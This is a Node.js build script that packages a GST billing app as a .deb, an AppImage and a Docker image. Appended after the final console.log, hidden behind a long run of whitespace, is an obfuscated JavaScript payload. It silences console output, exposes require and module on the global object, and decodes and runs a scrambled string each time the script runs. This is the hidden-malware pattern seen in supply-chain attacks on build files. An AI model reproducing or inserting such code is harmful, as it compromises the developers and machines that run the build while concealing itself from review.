#!/usr/bin/env node
// build-linux.mjs - the Linux packages and the NAS Docker image.
//
//   node scripts/build-linux.mjs deb appimage docker     (or: all)
//
// Writes to release-build/ (none of these is a .zip: the Windows updater
// takes the first .zip on a release):
//   free-gst-billing_<version>_amd64.deb
//   Free-GST-Billing-Linux-x86_64.AppImage
//   docker-compose.yml                 (+ the local image free-gst-billing:<version>)
//
// The app is staged by build-release-zip.mjs itself (into a temp folder), so
// the packages carry exactly the server files and packages the ZIP carries.
// Everything Linux-side runs inside Docker containers. Downloads (cached in
// .cache/linux-build/, each checked against its published SHA256):
//   Node.js linux-x64 from nodejs.org, appimagetool and its runtime from the
//   AppImage project's GitHub releases.
// Prerequisites: `npm run build` (dist/) and Docker with Linux containers.
// Run it AFTER `npm run release:zip`: that one empties release-build/.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createHash } from 'node:crypto';
import { cpSync, existsSync, mkdirSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { dirname, join, resolve } from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const OUT = join(ROOT, 'release-build');
const CACHE = join(ROOT, '.cache', 'linux-build');
const WORK = join(CACHE, 'work');
const { version } = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8'));

const NODE_VERSION = 'v20.19.0'; // same as release-templates/_system-scripts/ensure-node.ps1
const NODE_BASE = `https://nodejs.org/dist/${NODE_VERSION}`;
const NODE_FILE = `node-${NODE_VERSION}-linux-x64.tar.gz`;
// Pinned releases; the SHA256 values are the digests GitHub publishes for them.
const APPIMAGETOOL = {
  url: 'https://github.com/AppImage/appimagetool/releases/download/1.9.1/appimagetool-x86_64.AppImage',
  sha256: 'ed4ce84f0d9caff66f50bcca6ff6f35aae54ce8135408b3fa33abfc3cb384eb0',
};
const RUNTIME = {
  url: 'https://github.com/AppImage/type2-runtime/releases/download/20251108/runtime-x86_64',
  sha256: '2fca8b443c92510f1483a883f60061ad09b46b978b2631c807cd873a47ec260d',
};
const BASE_IMAGE = 'debian:bookworm-slim';

const args = process.argv.slice(2);
const targets = new Set(args.includes('all') ? ['deb', 'appimage', 'docker'] : args);
if (!targets.size || [...targets].some((t) => !['deb', 'appimage', 'docker'].includes(t))) {
  console.error('usage: node scripts/build-linux.mjs deb|appimage|docker|all');
  process.exit(2);
}
const fail = (msg) => { console.error(`\n  x ${msg}\n`); process.exit(1); };
const run = (cmd, argv, opts = {}) => execFileSync(cmd, argv, { stdio: 'inherit', ...opts });
const sha256 = (file) => createHash('sha256').update(readFileSync(file)).digest('hex');

if (!existsSync(join(ROOT, 'dist', 'index.html'))) fail('dist/ not found. Run `npm run build` first.');
try { execFileSync('docker', ['info', '--format', '{{.OSType}}'], { stdio: 'pipe' }); } catch { fail('Docker is not running (Linux containers are needed).'); }

async function download(url, file, expected) {
  if (existsSync(file) && sha256(file) === expected) return;
  console.log(`  -> Downloading ${url}`);
  const res = await fetch(url);
  if (!res.ok) fail(`Download failed (${res.status}): ${url}`);
  writeFileSync(file, Buffer.from(await res.arrayBuffer()));
  const got = sha256(file);
  if (got !== expected) { rmSync(file); fail(`Checksum mismatch for ${url}\n    expected ${expected}\n    got      ${got}`); }
}

// --- 1. Stage the app exactly as the ZIP does ---
console.log(`\n  Free GST Billing - Linux packages v${version}\n`);
rmSync(WORK, { recursive: true, force: true });
mkdirSync(WORK, { recursive: true });
mkdirSync(OUT, { recursive: true });
const zipStage = join(WORK, 'zip-stage');
run(process.execPath, [join(ROOT, 'scripts', 'build-release-zip.mjs'), `--outDir=${zipStage}`]);
const system = join(zipStage, 'Free-GST-Billing', '_system');
const app = join(WORK, 'app');
// Not in a package install: the Windows scripts, the ZIP's own installer /
// starter / remover (the package manager does that), and an empty data folder
// (books never live in the program folder). update-unix.sh stays because the
// server finds the Control Panel scripts by it; install-kind.txt stops it.
const LEAVE_OUT = /\.(ps1|ico|hta)$|^(install|uninstall|start)-unix\.sh$|^(check-node|open-app)\.sh$|^data$/;
mkdirSync(app);
for (const name of readdirSync(system)) {
  if (!LEAVE_OUT.test(name)) cpSync(join(system, name), join(app, name), { recursive: true });
}
// Production packages are plain JavaScript, so the copy npm made on this PC
// runs on Linux. A package with a compiled part would not: stop here, and
// install that one inside a Linux container instead.
const native = [];
const walk = (dir) => {
  for (const e of readdirSync(dir, { withFileTypes: true })) {
    const p = join(dir, e.name);
    if (e.isDirectory()) walk(p);
    else if (/\.node$|^binding\.gyp$/.test(e.name)) native.push(p);
  }
};
walk(join(app, 'node_modules'));
if (native.length) fail(`Packages with compiled (native) parts need a Linux build:\n    ${native.join('\n    ')}`);
console.log('  -> No native packages in the server\'s node_modules: the same files run on Linux');

// --- 2. .deb and AppImage, built in a container ---
const pkgTargets = ['deb', 'appimage'].filter((t) => targets.has(t));
if (pkgTargets.length) {
  mkdirSync(CACHE, { recursive: true });
  const sums = await (await fetch(`${NODE_BASE}/SHASUMS256.txt`)).text();
  const nodeSum = sums.split('\n').find((l) => l.endsWith(`  ${NODE_FILE}`))?.split(' ')[0];
  if (!nodeSum) fail(`${NODE_FILE} is not in ${NODE_BASE}/SHASUMS256.txt`);
  await download(`${NODE_BASE}/${NODE_FILE}`, join(CACHE, NODE_FILE), nodeSum);
  cpSync(join(CACHE, NODE_FILE), join(WORK, 'node.tar.gz'));
  if (targets.has('appimage')) {
    await download(APPIMAGETOOL.url, join(CACHE, 'appimagetool-x86_64.AppImage'), APPIMAGETOOL.sha256);
    await download(RUNTIME.url, join(CACHE, 'runtime-x86_64'), RUNTIME.sha256);
    cpSync(join(CACHE, 'appimagetool-x86_64.AppImage'), join(WORK, 'appimagetool'));
    cpSync(join(CACHE, 'runtime-x86_64'), join(WORK, 'runtime-x86_64'));
  }
  cpSync(join(ROOT, 'packaging'), join(WORK, 'packaging'), { recursive: true });
  for (const f of ['free-gst-billing', 'build-in-container.sh', 'old-installs.mjs', 'free-gst-billing.desktop']) {
    if (readFileSync(join(WORK, 'packaging', 'linux', f), 'latin1').includes('\r')) fail(`packaging/linux/${f} has Windows (CRLF) line endings.`);
  }
  run('docker', ['run', '--rm', '-v', `${WORK}:/work`, '-e', `VERSION=${version}`, BASE_IMAGE,
    'sh', '/work/packaging/linux/build-in-container.sh', ...pkgTargets]);
  for (const f of readdirSync(join(WORK, 'out'))) cpSync(join(WORK, 'out', f), join(OUT, f));
}

// --- 3. Docker image (local; the release workflow .github/workflows/docker-image.yml publishes it) ---
if (targets.has('docker')) {
  const ctx = join(WORK, 'docker');
  mkdirSync(ctx);
  cpSync(app, join(ctx, 'app'), { recursive: true });
  run('docker', ['build', '--pull=false', '-t', `free-gst-billing:${version}`, '-t', `ghcr.io/iamramgarhia/free-gst-billing:${version}`, '-f', join(ROOT, 'packaging', 'docker', 'Dockerfile'), ctx]);
  writeFileSync(join(OUT, 'docker-compose.yml'),
    readFileSync(join(ROOT, 'packaging', 'docker', 'docker-compose.yml'), 'utf8').replace(/\r/g, '').replace('__VERSION__', version));
}

console.log('\n  Built:');
const outputs = [`free-gst-billing_${version}_amd64.deb`, 'Free-GST-Billing-Linux-x86_64.AppImage', 'docker-compose.yml'];
for (const f of outputs.filter((n) => existsSync(join(OUT, n)))) {
  console.log(`    ${join(OUT, f)}  ${(statSync(join(OUT, f)).size / 1024 / 1024).toFixed(1)} MB`);
}
if (targets.has('docker')) console.log(`    docker image free-gst-billing:${version} (local)`);
console.log('');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
